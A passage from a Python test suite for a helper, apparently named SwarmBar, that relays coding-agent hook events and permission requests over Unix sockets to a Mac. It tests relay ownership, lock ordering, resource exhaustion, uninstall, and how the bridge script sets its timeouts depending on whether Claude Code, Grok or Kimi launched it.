        relay = helper.HookRelay(emit=sink, clock=self.clock)
        self.addCleanup(relay.close)
        self.assertEqual(relay.refresh(), [])
        self.relays.append(relay)
        if len(self.relays) > 1:
            self.assertTrue(wait_until(lambda: self.owner.follower_count() == len(self.relays) - 1))
        return relay, sink

    @property
    def owner(self):
        return self.relays[0].hubs[self.home]

    def time_passes(self, seconds, waiting):
        """The clock goes on by `seconds`, and the `waiting` threads that
        only wait for something have all woken since, as they would many times
        over. They are not waited for for long: one that does not pay when it
        wakes never says that it woke."""
        self.clock.advance(seconds)
        now = self.clock()
        for relay in self.relays:
            relay.heard()
        wait_until(lambda: sum(thread.is_alive() and at >= now for thread, at in list(self.paid.items()))
                   >= waiting, 5)

    def days_pass(self, days, waiting, each=lambda: None):
        for _ in range(days):
            # A day in one step is charged for in one step, so the home has a
            # minute after it, in which it earns what it does all along.
            self.time_passes(86400, waiting)
            self.time_passes(60, 0)
            each()

    def assert_nothing_is_lost(self, sinks, answers_with):
        """That a request made now is held, that every Mac hears of it, and
        that the answer one of them gives is the one its agent gets. And that
        what comes right behind it is heard as well."""
        name = os.urandom(8).hex()
        client = post_hook(self.home, "OpenCodePermission", {"sessionID": name})
        self.addCleanup(client.close)
        others = [post_hook(self.home, "Stop", {"session_id": name, "n": n}) for n in range(5)]
        for other in others:
            self.addCleanup(other.close)
        for sink in sinks:
            asked = sink.wait_for(lambda e: e.get("held") and e["body"].get("sessionID") == name)
            self.assertIsNotNone(asked, "a Mac was not told")
            self.assertTrue(wait_until(lambda: len(sink.matching(
                lambda e: e.get("event") == "hook" and e["body"].get("session_id") == name)) == 5))
        self.assertFalse(answered_within(client, 0.05))
        self.assertEqual(answers_with.handle_reply({"rid": asked["rid"], "body": {"by": name}}), {"ok": True})
        self.assertEqual(read_response(client)[2], {"by": name})
        for relay in self.relays:
            self.assertEqual(relay.owed(self.home), 0)
            self.assertEqual(relay.dropped_warnings(), [])

    def test_a_home_left_alone_for_a_week_owes_nothing(self):
        # Its first requests after a quiet weekend were turned away for what
        # its loops had used since the last one, and no Mac heard of them.
        relay, sink = self.relay()
        self.days_pass(7, waiting=2)
        self.assert_nothing_is_lost([sink], relay)

    def test_a_home_in_use_for_a_week_loses_nothing_when_a_second_mac_comes(self):
        # Another Mac's connection was the first the broker's loop had had in
        # all that time, and the home paid for the week in the next minutes.
        relay, sink = self.relay()
        self.days_pass(7, waiting=2, each=lambda: self.assert_nothing_is_lost([sink], relay))
        second, heard = self.relay()
        self.assert_nothing_is_lost([sink, heard], second)
        self.assert_nothing_is_lost([sink, heard], relay)

    def test_two_macs_that_heard_nothing_for_a_week_hear_what_comes(self):
        # Each end of the connection between them wakes as well: the one was
        # read no further for as long as its home then owed, and the home
        # itself was turned away for the other.
        relay, sink = self.relay()
        second, heard = self.relay()
        self.days_pass(7, waiting=4)
        self.assert_nothing_is_lost([sink, heard], second)
        self.days_pass(3, waiting=4)
        # And one of them goes, unheard all the while.
        self.relays.remove(second)
        second.close()
        self.assertTrue(wait_until(lambda: self.owner.follower_count() == 0))
        self.assert_nothing_is_lost([sink], relay)

    def test_a_follower_with_nobody_to_follow_for_a_week_reads_the_next_at_once(self):
        # Somebody has the home's lock and does not answer. Trying again and
        # again is what takes this one's time.
        import fcntl
        lock = os.open(os.path.join(self.home, ".swarmbar", "hook.lock"), os.O_RDWR | os.O_CREAT, 0o600)
        self.addCleanup(os.close, lock)
        fcntl.flock(lock, fcntl.LOCK_EX)
        relay, sink = self.relay()
        self.days_pass(7, waiting=1)
        broker = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self.addCleanup(broker.close)
        broker.settimeout(10)
        broker.bind(os.path.join(self.home, ".swarmbar", "broker.sock"))
        broker.listen(1)
        conn = broker.accept()[0]
        self.addCleanup(conn.close)
        conn.sendall(helper.encode_lines(
            {"event": "hook", "rid": "r%d" % n, "path": "/hook/Stop", "body": {}} for n in range(20)))
        self.assertTrue(wait_until(lambda: len(sink.events) == 20))
        self.assertEqual(relay.dropped_warnings(), [])

    def test_a_request_is_paid_for_while_it_waits(self):
        # As long as one may, at a cost for waking that a slow host of many
        # homes might have. In one sum at the end it is the home's next
        # request that would have to pay.
        relay, sink = self.relay()
        self.waking = 0.05
        client = post_hook(self.home, "OpenCodePermission", {"sessionID": "s"})
        self.addCleanup(client.close)
        asked = sink.wait_for(lambda e: e.get("held"))
        for _ in range(11):
            self.time_passes(30, waiting=3)
        self.assertFalse(answered_within(client, 0.05))
        self.assertEqual(relay.handle_reply({"rid": asked["rid"], "body": {}}), {"ok": True})
        self.assertEqual(read_response(client)[2], {})
        self.assert_nothing_is_lost([sink], relay)

    def test_a_loop_that_cannot_accept_does_not_spin(self):
        # With no descriptor to spare on Linux the connection goes on
        # waiting, and the loop was back for it at once, over and over, at
        # the expense of a home that others had left without one.
        relay, _ = self.relay()
        rests, tries = [], []
        stopped, self.owner.stopped = self.owner.stopped, mock.Mock()
        self.addCleanup(setattr, self.owner, "stopped", stopped)
        self.owner.stopped.wait.side_effect = rests.append
        full = OSError(errno.EMFILE, "Too many open files")

        def accept(server):
            tries.append(1)
            if len(tries) < 20:
                raise full
            return real(server)
        real = helper.socketserver.UnixStreamServer.get_request
        with mock.patch.object(helper.socketserver.UnixStreamServer, "get_request", accept):
            client = post_hook(self.home, "Stop", {})
            self.addCleanup(client.close)
            self.assertEqual(read_response(client)[2], {})
        self.assertEqual(rests, [helper.REFUSAL_SECONDS] * 19)


# A whole helper whose child that binds one home's sockets is held up until a
# file is there. argv: the helper, that home, where the child is to write its
# pid, and the file it waits for.
BIND_HELD_UP = r"""
import importlib.util, sys
helper_path, home, said, go = sys.argv[1:]
spec = importlib.util.spec_from_file_location("swarmbar_helper", helper_path)
helper = importlib.util.module_from_spec(spec)
spec.loader.exec_module(helper)
helper.STEP_SOURCE = helper.STEP_SOURCE.replace("def run_child(argv):\n", '''def run_child(argv):
    if argv[1] == "bind" and argv[2].startswith(%r):
        import time
        with open(%r, "w") as out:
            out.write("%%d\\n" %% os.getpid())
        while not os.path.exists(%r):
            time.sleep(0.01)
''' % (home + "/", said, go))
helper.main()
"""


class RelayEndsTests(unittest.TestCase):
    """The end of a helper, or of one of its homes, in the middle of another
    home's beginning. A helper that does not go keeps the lock of every home
    it had yet to let go of, and the one that comes after it can serve none
    of them: their agents' requests wait for an answer nobody is asked for."""

    # What comes back at all comes back well inside this.
    COMES_BACK = 20

    def setUp(self):
        self.base = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sbe-"))
        self.addCleanup(shutil.rmtree, self.base, True)
        self.homes = [os.path.join(self.base, name) for name in ("a", "b")]
        self.a, self.b = self.homes
        for home in self.homes:
            os.makedirs(os.path.join(home, ".swarmbar"))
            open(os.path.join(home, ".swarmbar", "swarmbar-remote-hook.sh"), "w").close()
        for patch in (
                mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": ":".join(self.homes)}),
                mock.patch.object(helper, "LOCK_RETRY_SECONDS", 0.05),
                mock.patch.object(helper, "SERVE_POLL_SECONDS", 0.05),
                mock.patch.object(helper, "HOLD_POLL_SECONDS", 0.05),
                mock.patch.object(helper, "agent_processes", return_value=[])):
            patch.start()
            self.addCleanup(patch.stop)
        self.others = set(threading.enumerate())

    def loops(self):
        """The loops of this test's relays that are running."""
        return [thread for thread in threading.enumerate()
                if thread.name == "swarmbar-hook-server" and thread not in self.others]

    def comes_back(self, work):
        """work(), on a thread of its own, and what it returned. One that is
        stuck fails the test instead of stopping it."""
        result = []
        thread = threading.Thread(target=lambda: result.append(work()))
        thread.daemon = True
        thread.start()
        thread.join(self.COMES_BACK)
        self.assertFalse(thread.is_alive(), "still not back")
        return result[0] if result else None

    def relay(self):
        sink = EventSink()
        relay = helper.HookRelay(emit=sink)

        def close():
            closing = threading.Thread(target=relay.close)
            closing.daemon = True
            closing.start()
            # Not for good, or one that is stuck would stop the tests here.
            closing.join(5)
        self.addCleanup(close)
        return relay, sink

    def connect(self, home, name="hook.sock"):
        client = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self.addCleanup(client.close)
        client.settimeout(5)
        client.connect(os.path.join(home, ".swarmbar", name))
        return client

    def assert_served_by_the_next(self, homes):
        """That a helper which comes now serves `homes` itself, and that what
        is asked there reaches its Mac."""
        relay, sink = self.relay()
        self.assertEqual(self.comes_back(relay.refresh), [])
        self.assertEqual([relay.hubs[home].role for home in homes], ["owner"] * len(homes))
        self.assert_told(sink, homes)
        return relay, sink

    def assert_told(self, sink, homes):
        """That a hook posted in each of `homes` now reaches this Mac."""
        for home in homes:
            body = {"session_id": os.urandom(8).hex()}
            client = post_hook(home, "Stop", body)
            self.assertEqual(read_response(client)[2], {})
            client.close()
            self.assertIsNotNone(sink.wait_for(lambda e: e.get("home") == home and e["body"] == body))

    def test_a_home_whose_set_up_outlasts_the_relay_is_taken_down(self):
        # Its accept loop asks the relay about each connection, and taking it
        # down waits for the loop. Done with the relay's lock held, that was
        # the end of everything here, the loop that reads the Mac's requests
        # included, for whoever made a connection in that moment.
        relay, _ = self.relay()
        start, refuses, asked = helper.HookHome.start, helper.HookHome.refuses, threading.Event()

        def outlasting(hub):
            start(hub)
            if hub.home == self.b:
                # The Mac has gone meanwhile, and somebody connects.
                relay.close()
                self.connect(hub.home)
                self.assertTrue(asked.wait(10))

        def asking(hub):
            if hub.home == self.b:
                asked.set()
                hub.stopped.wait(10)
            return refuses(hub)
        with mock.patch.object(helper.HookHome, "start", outlasting), \
                mock.patch.object(helper.HookHome, "refuses", asking), \
                mock.patch.object(helper, "STOP_SECONDS", 60, create=True):
            self.assertEqual(self.comes_back(relay.refresh), [])
        self.comes_back(relay.heard)
        self.assertEqual(list(relay.hubs), [self.a])
        self.assertEqual(self.loops(), [])
        self.assert_served_by_the_next(self.homes)

    def test_no_lock_is_held_while_what_may_need_it_is_waited_for(self):
        # Whatever two threads here could keep each other waiting for, once
        # they met. All that a home goes through is gone through, with two
        # Macs, by the children root has do it.
        watch = LockWatch(self)
        for patch in (mock.patch.object(helper, "STEP_CHILD", True),
                      mock.patch.object(helper, "USER_STEP_SECONDS", 20),
                      mock.patch.object(helper, "peer_chain", return_value=["sh", "claude"]),
                      mock.patch.object(helper, "_TURN", helper.OutputTurn())):
            patch.start()
            self.addCleanup(patch.stop)
        late = os.path.join(self.b, ".swarmbar", "swarmbar-remote-hook.sh")
        os.unlink(late)
        relays, sinks = [], []
        for _ in range(2):
            relay, sink = self.relay()
            relay.write = watch.waiting(relay.write, "the Mac")
            relay.refresh()
            relays.append(relay)
            sinks.append(sink)
        owner, follower = relays
        self.assertTrue(wait_until(lambda: owner.hubs[self.a].follower_count() == 1))

        def ask(home, sink):
            name = os.urandom(8).hex()
            client = post_hook(home, "PermissionRequest", {"session_id": name})
            self.addCleanup(client.close)
            asked = sink.wait_for(lambda e: e.get("held") and e["body"]["session_id"] == name)
            self.assertIsNotNone(asked)
            return client, asked["rid"]
        for relay, sink in zip(relays, sinks):
            client, rid = ask(self.a, sink)
            self.assertEqual(relay.handle_reply({"rid": rid, "body": {}}), {"ok": True})
            read_response(client)
        # The owner goes with a request held, too suddenly to say so, and
        # with another home not set up yet, and the follower takes over.
        _, rid = ask(self.a, sinks[1])
        owner.hubs[self.a].broadcast = lambda lines, wait=True: None
        open(late, "w").close()
        start = helper.HookHome.start

        def outlasting(hub):
            start(hub)
            owner.close()
        with mock.patch.object(helper.HookHome, "start", outlasting):
            self.comes_back(owner.refresh)
        self.assertIsNotNone(sinks[1].wait_for(is_resolved(rid)))
        self.assertTrue(wait_until(lambda: follower.hubs[self.a].role == "owner"))
        ask(self.a, sinks[1])
        self.comes_back(follower.close)

        order = watch.ORDER.index
        wrong = [(held, taken) for held, taken in watch.orders
                 if held not in watch.ORDER or taken in watch.ORDER and order(held) >= order(taken)]
        self.assertEqual(wrong, [])
        self.assertEqual(watch.waits - watch.MAY_WAIT, set())
        self.assertEqual(watch.endless, set())
        # And it did see them.
        self.assertEqual(watch.MAY_WAIT - watch.waits, set())
        self.assertLessEqual({("HookHome.transition", "HookRelay.lock"), ("HookHome.turn", "HookRelay.lock"),
                              ("HookHome.transition", "HookHome.lock"), ("HookHome.lock", "send_lock")},
                             watch.orders)

    def test_a_loop_that_does_not_end_keeps_no_other_home(self):
        # A home's sockets are made by a step that runs as its owner, and
        # another process of theirs that has one as well can take a
        # connection this loop was about to. The loop then waits for the next
        # for as long as they like, and the end of it was waited for as long.
        gate, stuck = threading.Event(), threading.Event()
        self.addCleanup(gate.set)
        accept = helper._QuietServer.get_request
        relay, _ = self.relay()

        def taken(server):
            if server.hub.relay is relay and server.hub.home == self.a:
                stuck.set()
                gate.wait(60)
            return accept(server)
        with mock.patch.object(helper._QuietServer, "get_request", taken, create=True), \
                mock.patch.object(helper, "STOP_SECONDS", 0.2, create=True):
            self.assertEqual(relay.refresh(), [])
            self.connect(self.a)
            self.assertTrue(stuck.wait(10))
            self.comes_back(relay.close)
            self.assert_served_by_the_next(self.homes)

    def test_a_step_that_outlives_its_helper_takes_nothing_from_the_next(self):
        # The next helper had bound the home's sockets by the time this one's
        # child got round to it. The child removed them as a dead owner's and
        # made two that nobody listened on, so no hook of that home was heard
        # again, and nothing said so.
        said, go = os.path.join(self.base, "said"), os.path.join(self.base, "go")
        self.addCleanup(lambda: os.path.isdir(self.base) and open(go, "w").close())
        gone = subprocess.Popen(
            [sys.executable, "-I", "-B", "-c", BIND_HELD_UP, helper.__file__, self.b, said, go],
            stdin=subprocess.PIPE, stdout=subprocess.DEVNULL,
            env=dict(os.environ, SWARMBAR_HELPER_STEP_CHILD="1"))
        self.addCleanup(gone.kill)
        self.assertTrue(wait_until(lambda: os.path.exists(said) and os.path.getsize(said), 30))
        with open(said) as handle:
            child = int(handle.read())
        gone.stdin.close()
        gone.wait(30)
        relay, sink = self.relay()
        self.assertEqual(relay.refresh(), [])
        self.assert_told(sink, [self.a])

        def ended():
            try:
                os.kill(child, 0)
                return False
            except ProcessLookupError:
                return True
        self.assertFalse(ended())
        # It gets round to it now, and goes.
        open(go, "w").close()
        self.assertTrue(wait_until(ended, 30))
        self.assertTrue(wait_until(lambda: relay.hubs[self.b].role == "owner"))
        self.assert_told(sink, self.homes)

    def test_a_removal_leaves_the_sockets_of_a_helper_that_has_come_since(self):
        # The same Mac back again, or another. It took each home over as soon
        # as this helper let go of it, and served sockets that were then
        # removed from under it.
        def come(relay, seconds):
            came.append(self.assert_served_by_the_next(self.homes))
            return settle(relay, seconds)
        settle = helper.settle_refresh
        for child in (False, True):
            relay, came = self.relay()[0], []
            with mock.patch.object(helper, "STEP_CHILD", child), \
                    mock.patch.object(helper, "USER_STEP_SECONDS", 20):
                self.assertEqual(relay.refresh(), [])
                with mock.patch.object(helper, "settle_refresh", come), \
                        mock.patch.object(helper, "other_watchers", return_value=0), \
                        mock.patch.object(helper, "remove_own_helper", return_value=(None, None)), \
                        mock.patch.object(helper, "remove_sudoers_rule", return_value=(None, None)):
                    result = helper.uninstall(relay)
                self.assertEqual(result["removed"], [])
                self.assertEqual(result["kept"], [
                    {"path": home + "/.swarmbar", "reason": "another SwarmBar is using it"}
                    for home in self.homes])
                ((since, sink),) = came
                self.assert_told(sink, self.homes)
                self.comes_back(since.close)

    def test_followers_that_do_not_read_keep_nobody_waiting_at_the_end(self):
        # Anyone in the home can follow it, and leave no room for the word
        # that its requests are over. Each was waited for before the home was
        # let go of, and every home after it with them.
        with mock.patch.object(helper, "BROKER_SEND_TIMEOUT", 60):
            relay, sink = self.relay()
            self.assertEqual(relay.refresh(), [])
            hub = relay.hubs[self.a]
            for _ in range(3):
                self.connect(self.a, "broker.sock")
            self.assertTrue(wait_until(lambda: hub.follower_count() == 3))
            client = post_hook(self.a, "OpenCodePermission", {"sessionID": "s"})
            self.addCleanup(client.close)
            self.assertIsNotNone(sink.wait_for(lambda e: e.get("held")))
            # And one that has a thread waiting for it already.
            for conn in hub.followers:
                for size in (4096, 1):
                    try:
                        while True:
                            os.write(conn.fileno(), b"x" * size)
                    except BlockingIOError:
                        pass
            sending = threading.Thread(target=hub.broadcast, args=(b"y",))
            sending.daemon = True
            sending.start()
            self.assertTrue(wait_until(lambda: any(lock.locked() for lock in list(hub.followers.values()))))
            self.comes_back(relay.close)
            self.assertTrue(connection_dropped(client))
        self.assert_served_by_the_next(self.homes)

    def fail_to_start(self, name, spare):
        """Lets only `spare` more threads called `name` start, until the
        returned list is emptied."""
        failing, start, left = [True], threading.Thread.start, [spare]

        def starting(thread):
            if failing and thread.name == name:
                left[0] -= 1
                if left[0] < 0:
                    raise RuntimeError("can't start new thread")
            start(thread)
        patch = mock.patch.object(threading.Thread, "start", starting)
        patch.start()
        self.addCleanup(patch.stop)
        return failing

    def test_a_home_there_is_no_thread_for_is_served_once_there_is(self):
        # Half served, with a loop for one of its sockets and none for the
        # other, it said nothing of it and was never tried again, and the end
        # of the loop that had not begun was waited for for good.
        for spare in (0, 1):
            before = open_descriptors()
            first, _ = self.relay()
            self.assertEqual(first.refresh(), [])
            second, sink = self.relay()
            self.assertEqual(second.refresh(), [])
            hub = second.hubs[self.a]
            self.assertEqual(hub.role, "follower")
            failing = self.fail_to_start("swarmbar-hook-server", spare)
            self.comes_back(first.close)
            self.assertTrue(wait_until(lambda: hub.error))
            self.assertIn("thread", hub.error)
            self.assertTrue([w for w in second.refresh() if self.a in w and "thread" in w])
            self.assertEqual(hub.servers, [])
            self.assertTrue(wait_until(lambda: not self.loops()))
            failing.clear()
            self.assertTrue(wait_until(lambda: all(
                hub.role == "owner" for hub in second.hubs.values())))
            self.assertEqual(second.refresh(), [])
            self.assert_told(sink, self.homes)
            self.comes_back(second.close)
            self.assertTrue(wait_until(lambda: open_descriptors() <= before))

    def test_a_home_there_is_no_descriptor_for_keeps_none(self):
        # Bound by its step and served by nobody, a socket takes connections
        # in for as long as it is open, and an agent waits for its answer.
        make = helper._QuietServer
        for spare in (0, 1):
            before, made = open_descriptors(), []

            def making(*args, **kwargs):
                if len(made) == spare:
                    raise OSError(errno.EMFILE, "Too many open files")
                made.append(1)
                return make(*args, **kwargs)
            relay, sink = self.relay()
            with mock.patch.object(helper, "_QuietServer", making):
                warnings = relay.refresh()
            self.assertEqual(len([w for w in warnings if "Too many open files" in w]), 2, warnings)
            self.assertEqual((relay.hubs, self.loops(), open_descriptors()), ({}, [], before))
            with self.assertRaises(ConnectionRefusedError):
                self.connect(self.a)
            self.assertEqual(relay.refresh(), [])
            self.assert_told(sink, self.homes)
            self.comes_back(relay.close)
            self.assertEqual(self.loops(), [])


class BridgeScriptTests(unittest.TestCase):
    """swarmbar-remote-hook.sh itself, with ps and curl replaced on PATH.

    Grok imports Claude-compatible hooks, so it runs this same script, and
    it takes a hook that runs past about 3 seconds as consent. Only Claude
    Code's PermissionRequest is ever held, so everything else has a short,
    fixed wait whether or not the helper answers."""

    SCRIPT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "swarmbar-remote-hook.sh")

    def setUp(self):
        self.base = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sbb-"))
        self.addCleanup(shutil.rmtree, self.base, True)
        self.bin = os.path.join(self.base, "bin")
        os.mkdir(self.bin)
        self.args = os.path.join(self.base, "curl-args")

    def tool(self, name, text):
        path = os.path.join(self.bin, name)
        with open(path, "w") as handle:
            handle.write("#!/bin/sh\n" + text)
        os.chmod(path, 0o755)

    def table(self, names):
        """A process table in which the script's parent is names[0], its
        parent names[1], and so on."""
        pid, rows = os.getpid(), []
        for depth, name in enumerate(names):
            parent = 90000 + depth
            rows.append("%d %d %s %s --flag" % (pid, parent, name, name))
            pid = parent
        return "\n".join(rows) + "\n"

    # A ps that is asked about one process, the last word it is given, as the
    # script asks, and says nothing of any other.
    PS = """for pid; do :; done
printf '%%s\\n' "$*" >> "%s"
awk -v pid="$pid" '$1 == pid { sub(/^[^ ]+ /, ""); print }' <<'EOF'
%sEOF
"""

    def put_ps(self, table):
        self.asked = os.path.join(self.base, "ps-args")
        self.tool("ps", self.PS % (self.asked, table))

    def run_bridge(self, event, names=None, ps_fails=False, real_curl=False):
        if ps_fails:
            self.tool("ps", "exit 1\n")
        else:
            self.put_ps(self.table(names or []))
        if not real_curl:
            self.tool("curl", 'printf "%%s\\n" "$@" > "%s"\nprintf "{}"\n' % self.args)
        env = {"PATH": self.bin + ":/usr/bin:/bin", "HOME": self.base}
        began = time.monotonic()
        done = subprocess.run(["sh", self.SCRIPT, event], input=b"{}", env=env,
                              stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=30)
        return done, time.monotonic() - began

    def wait(self):
        with open(self.args) as handle:
            args = handle.read().split("\n")
        return args[args.index("-m") + 1]

    def test_claude_permission_request_may_be_held(self):
        self.run_bridge("PermissionRequest", ["bash", "claude", "zsh"])
        self.assertEqual(self.wait(), "350")

    @unittest.skipIf(sys.platform.startswith("linux"), "Linux says it in /proc")
    def test_grok_permission_request_never_waits_long(self):
        for chain in (["grok"], ["sh", "grok"], ["claude", "grok"], ["bash", "claude", "grok"]):
            self.run_bridge("PermissionRequest", chain)
            self.assertEqual(self.wait(), "2", chain)

    @unittest.skipIf(sys.platform.startswith("linux"), "Linux says it in /proc")
    def test_grok_by_argv0_counts(self):
        # Darwin cuts comm, a full path, to 16 characters.
        self.put_ps("%d 90000 /Users/u/.local/ /Users/u/.local/bin/grok\n" % os.getpid())
        self.tool("curl", 'printf "%%s\\n" "$@" > "%s"\n' % self.args)
        subprocess.run(["sh", self.SCRIPT, "PermissionRequest"], input=b"{}",
                       env={"PATH": self.bin + ":/usr/bin:/bin", "HOME": self.base},
                       stdout=subprocess.PIPE, timeout=30)
        self.assertEqual(self.wait(), "2")

    def test_only_the_scripts_own_ancestors_are_looked_at(self):
        # Every process on the machine used to be listed, with its arguments,
        # and somebody else's few thousand took longer than Grok waits.
        self.run_bridge("PermissionRequest", ["bash", "claude", "zsh"])
        self.assertEqual(self.wait(), "350")
        if sys.platform.startswith("linux"):
            self.assertFalse(os.path.exists(self.asked), "ps was run")
            return
        with open(self.asked) as handle:
            asked = handle.read().split("\n")[:-1]
        self.assertEqual(asked, ["-o ppid= -o comm= -o args= -p %d" % pid
                                 for pid in [os.getpid(), 90000, 90001, 90002]])
        # Nor is any of them at an event that is never held.
        os.remove(self.asked)
        self.run_bridge("Stop", ["bash", "claude"])
        self.assertFalse(os.path.exists(self.asked))

    def test_grok_is_found_among_real_processes(self):
        # A shell by the name of grok, with one between it and the script, and
        # the machine's own ps or /proc to say so: by argv0 alone, and as a
        # program of that name, where the system runs a copy of its shell.
        shell = next(each for each in ("/bin/bash", "/usr/bin/bash") if os.path.exists(each))
        grok = os.path.join(self.bin, "grok")
        shutil.copy(shell, grok)
        self.tool("curl", 'printf "%%s\\n" "$@" > "%s"\n' % self.args)
        env = {"PATH": self.bin + ":/usr/bin:/bin", "HOME": self.base}
        asks = 'sh -c \'sh "$0" PermissionRequest; :\' "$0"; :'
        for name, argv, expected in (
                ("argv0", [shell, "-c", 'exec -a /opt/x/grok "$1" -c "$2" "$0"', self.SCRIPT, shell, asks], "2"),
                ("program", [grok, "-c", asks, self.SCRIPT], "2"),
                ("neither", [shell, "-c", asks, self.SCRIPT], "350")):
            done = subprocess.run(argv, input=b"{}", env=env, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=30)
            if name == "program" and done.returncode < 0:
                continue
            self.assertEqual(done.stderr, b"", name)
            self.assertEqual(self.wait(), expected, name)
            os.remove(self.args)

    def test_an_unreadable_process_table_keeps_the_long_wait(self):
        # Only Grok seen in the chain shortens a PermissionRequest: anything
        # else might be Claude Code waiting on a held approval.
        self.run_bridge("PermissionRequest", ps_fails=True)
        self.assertEqual(self.wait(), "350")

    def test_events_never_held_wait_briefly(self):
        for event in ("PreToolUse", "Notification", "Stop", "SessionStart"):
            self.run_bridge(event, ["bash", "claude"])
            self.assertEqual(self.wait(), "2", event)

    def test_answer_is_printed(self):
        done, _ = self.run_bridge("Stop", ["claude"])
        self.assertEqual(done.stdout, b"{}")
        self.assertEqual(done.returncode, 0)

    @unittest.skipIf(sys.platform.startswith("linux"), "Linux says it in /proc")
    @unittest.skipUnless(shutil.which("curl"), "needs curl")
    def test_a_stalled_helper_leaves_grok_at_its_own_prompt(self):
        # The helper's socket accepts and never answers, as a stalled helper
        # does. Grok hears nothing well inside its 3 seconds, so it shows
        # its own prompt: curl is given two and keeps to them. The rest is
        # what this machine takes to start it all.
        directory = os.path.join(self.base, ".swarmbar")
        os.mkdir(directory, 0o700)
        server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self.addCleanup(server.close)
        server.bind(os.path.join(directory, "hook.sock"))
        server.listen(8)
        self.tool("curl", 'printf "%%s\\n" "$@" > "%s"\nexec "%s" "$@"\n' % (self.args, shutil.which("curl")))
        done, took = self.run_bridge("PermissionRequest", ["sh", "grok"], real_curl=True)
        self.assertEqual(done.stdout, b"")
        self.assertEqual(done.returncode, 0)
        self.assertEqual(self.wait(), "2")
        self.assertLess(took, AT_ONCE)


class HomeAgentTests(unittest.TestCase):
    """home_agent: a relayed agent stands only as a process this helper
    sees running as the home's owner, under that name and start token."""

    AGENT = {"pid": 700, "name": "kimi-code", "start": "12345"}

    def check(self, table, start="12345", uid=1000, agent=None, code=0):
        runner = FakeRunner(ps=table, ps_code=code)
        with mock.patch.object(helper, "run_command", side_effect=runner), \
                mock.patch.object(helper, "process_start", return_value=start), \
                mock.patch("pwd.getpwuid", side_effect=KeyError("no such uid")):
            with on_darwin():
                result = helper.home_agent(dict(agent or self.AGENT), uid)
            if not code:
                # Linux reads the same from /proc, and starts nothing.
                before = len(runner.calls)
                with on_linux(runner.table):
                    self.assertEqual(helper.home_agent(dict(agent or self.AGENT), uid), result)
                self.assertEqual(len(runner.calls), before)
        return result, runner.calls

    def test_the_owners_own_process_stands(self):
        result, calls = self.check("  700   600  1000 u pts/1 kimi-code kimi-code\n")
        self.assertEqual(result, self.AGENT)
        self.assertEqual(calls[0][0], "ps")
        self.assertEqual(calls[0][-2:], ["-p", "700"])

    def test_another_users_process_is_dropped(self):
        self.assertIsNone(self.check("  700   600     0 root pts/1 kimi-code kimi-code\n")[0])
        self.assertIsNone(self.check("  700   600  1001 v pts/1 kimi-code kimi-code\n")[0])

    def test_anything_unproven_is_dropped(self):
        row = "  700   600  1000 u pts/1 kimi-code kimi-code\n"
        # Gone, another program, a new process handed the pid, ps failing.
        self.assertIsNone(self.check("")[0])
        self.assertIsNone(self.check(row.replace("kimi-code kimi-code", "bash -bash"))[0])
        self.assertIsNone(self.check(row, start="99999")[0])
        self.assertIsNone(self.check(row, start=None)[0])
        self.assertIsNone(self.check(row, code=1)[0])
        # A malformed claim or owner never reaches ps.
        result, calls = self.check(row, agent={"pid": 700, "name": "claude", "start": "1"})
        self.assertIsNone(result)
        self.assertEqual(calls, [])
        self.assertIsNone(self.check(row, uid=None)[0])
        self.assertIsNone(self.check(row, uid=True)[0])


class PeerChainTests(unittest.TestCase):
    """peer_chain itself, against a fake process table."""

    def on_each(self, table, peer, code=0):
        """Yields (system, runner) with the peer and its process table in
        place, on each system in turn."""
        for system, patched in on_each_system(FakeTable(table)):
            runner = FakeRunner(ps=table, ps_code=code)
            with mock.patch.object(helper, "run_command", side_effect=runner), \
                    mock.patch.object(helper, "peer_pid", return_value=peer), \
                    mock.patch.object(helper, "peer_uid", return_value=1000), \
                    mock.patch("pwd.getpwuid", side_effect=KeyError("no such uid")), patched, \
                    self.subTest(system=system):
                yield system, runner

    def test_peer_chain_names_the_peer_and_its_ancestors(self):
        table = (
            "  900   800 1000 u ? curl            curl -s --unix-socket x\n"
            "  800   700 1000 u ? swarmbar-remote /bin/bash /home/u/.swarmbar/swarmbar-remote-hook.sh Stop\n"
            "  700   600 1000 u ? /Users/u/.loc   /Users/u/.local/bin/claude --resume\n"
            "  600   500 1000 u ? -bash           -bash\n"
            "  500   400 1000 u ? tmux: server    tmux\n"
            "  400   400 1000 u ? /Applications/Te /Applications/Terminal.app/Contents/MacOS/Terminal\n"
            # Not in the chain, so never asked about.
            "  300     1 1000 u ? claude          claude\n"
        )
        for system, runner in self.on_each(table, 900):
            self.assertEqual(helper.peer_chain(None),
                             ["curl", "swarmbar-remote", "claude", "bash", "tmux:", "Terminal"])
            # One process at a time: how many others the host runs, and how
            # long their arguments are, is somebody else's to choose.
            asked = [call[call.index("-p") + 1] for call in runner.calls]
            self.assertEqual(asked, ["900", "800", "700", "600", "500", "400"]
                             if system == "Darwin" else [])

    KIMI_TABLE = (
        "  900   800 1000 u ? curl            curl -s --unix-socket x\n"
        "  800   700 1000 u ? sh              /bin/sh /home/u/.swarmbar/swarmbar-remote-kimi-hook.sh PermissionRequest\n"
        "  700   600 1000 u ? kimi-code       kimi-code\n"
        "  600   500 1000 u ? bash            -bash\n"
        "  500     1 1000 u ? claude          claude --resume\n"
    )

    def test_peer_agent_is_the_kimi_process_above_the_hook(self):
        for _ in self.on_each(self.KIMI_TABLE, 900):
            with mock.patch.object(helper, "process_start", return_value="12345"):
                self.assertEqual(helper.peer_agent(None),
                                 {"pid": 700, "name": "kimi-code", "start": "12345"})

    def test_peer_agent_is_only_ever_the_nearest_agent(self):
        # The nearest agent ran the hook. A Kimi further up is not it.
        table = self.KIMI_TABLE.replace("kimi-code       kimi-code", "codex           codex")
        for _ in self.on_each(table, 900):
            with mock.patch.object(helper, "process_start", return_value="12345"):
                self.assertIsNone(helper.peer_agent(None))

    def test_peer_agent_without_a_start_time_is_none(self):
        for _ in self.on_each(self.KIMI_TABLE, 900):
            with mock.patch.object(helper, "process_start", return_value=None):
                self.assertIsNone(helper.peer_agent(None))
        with mock.patch.object(helper, "peer_pid", return_value=None):
